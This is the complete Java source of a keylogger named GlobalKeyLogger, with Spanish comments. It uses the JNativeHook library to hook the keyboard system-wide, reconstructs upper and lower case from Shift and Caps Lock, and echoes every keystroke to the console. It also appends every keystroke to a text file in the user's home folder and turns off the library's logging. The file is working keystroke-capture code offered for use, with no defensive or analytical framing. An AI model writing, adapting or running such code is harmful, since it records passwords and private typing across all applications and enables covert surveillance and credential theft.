package com.mycompany.globalkeylogger;

import org.jnativehook.GlobalScreen;
import org.jnativehook.NativeHookException;
import org.jnativehook.keyboard.NativeKeyEvent;
import org.jnativehook.keyboard.NativeKeyListener;

import java.io.BufferedWriter;
import java.io.FileWriter;
import java.io.IOException;
import java.awt.Toolkit;
import java.awt.event.KeyEvent;
import java.util.logging.Level;
import java.util.logging.Logger;

public class GlobalKeyLogger implements NativeKeyListener {

    private static final String RUTA = System.getProperty("user.home") + "\\registro_teclas.txt";
    private BufferedWriter writer;

    public GlobalKeyLogger() {
        try {
            writer = new BufferedWriter(new FileWriter(RUTA, true));
        } catch (IOException e) {
            System.err.println("No se pudo abrir archivo para escribir: " + e.getMessage());
            System.exit(1);
        }
    }

    @Override
    public void nativeKeyPressed(NativeKeyEvent e) {
        try {
            String texto = mapearTecla(e);
            if (texto != null) {
                System.out.print(texto);
                writer.write(texto);
                writer.flush();
            }
            if (e.getKeyCode() == NativeKeyEvent.VC_ESCAPE) {
                cerrar();
                System.out.println("\nLectura terminada.");
                System.exit(0);
            }
        } catch (IOException ex) {
            System.err.println("Error al escribir en archivo: " + ex.getMessage());
        }
    }

    // Mapeo con Shift y Caps Lock
    private String mapearTecla(NativeKeyEvent e) {
        int keyCode = e.getKeyCode();

        // Manejo de teclas especiales
        switch (keyCode) {
            case NativeKeyEvent.VC_SPACE:
                return " ";
            case NativeKeyEvent.VC_ENTER:
                return "\n";
            case NativeKeyEvent.VC_BACKSPACE:
                return " (BACKSPACE) ";
        }

        // Para letras: controla mayúsculas/minúsculas con shift y caps lock
        char keyChar = e.getKeyChar();
        if (Character.isLetter(keyChar)) {
            boolean shift = (e.getModifiers() & NativeKeyEvent.SHIFT_MASK) != 0;
            boolean capsLock = Toolkit.getDefaultToolkit().getLockingKeyState(KeyEvent.VK_CAPS_LOCK);

            if (capsLock ^ shift) {
                keyChar = Character.toUpperCase(keyChar);
            } else {
                keyChar = Character.toLowerCase(keyChar);
            }
            return String.valueOf(keyChar);
        }

        // Para otros caracteres, devuelve el texto directo
        return NativeKeyEvent.getKeyText(keyCode);
    }

    @Override
    public void nativeKeyReleased(NativeKeyEvent e) {
    }

    @Override
    public void nativeKeyTyped(NativeKeyEvent e) {
    }

    public void cerrar() {
        try {
            if (writer != null) writer.close();
            GlobalScreen.unregisterNativeHook();
        } catch (Exception e) {
        }
    }

    public static void main(String[] args) {
        Logger logger = Logger.getLogger(GlobalScreen.class.getPackage().getName());
        logger.setLevel(Level.OFF);
        logger.setUseParentHandlers(false);

        GlobalKeyLogger keyLogger = new GlobalKeyLogger();

        try {
            GlobalScreen.registerNativeHook();
        } catch (NativeHookException e) {
            System.err.println(e.getMessage());
            System.exit(1);
        }

        GlobalScreen.addNativeKeyListener(keyLogger);
    }
}
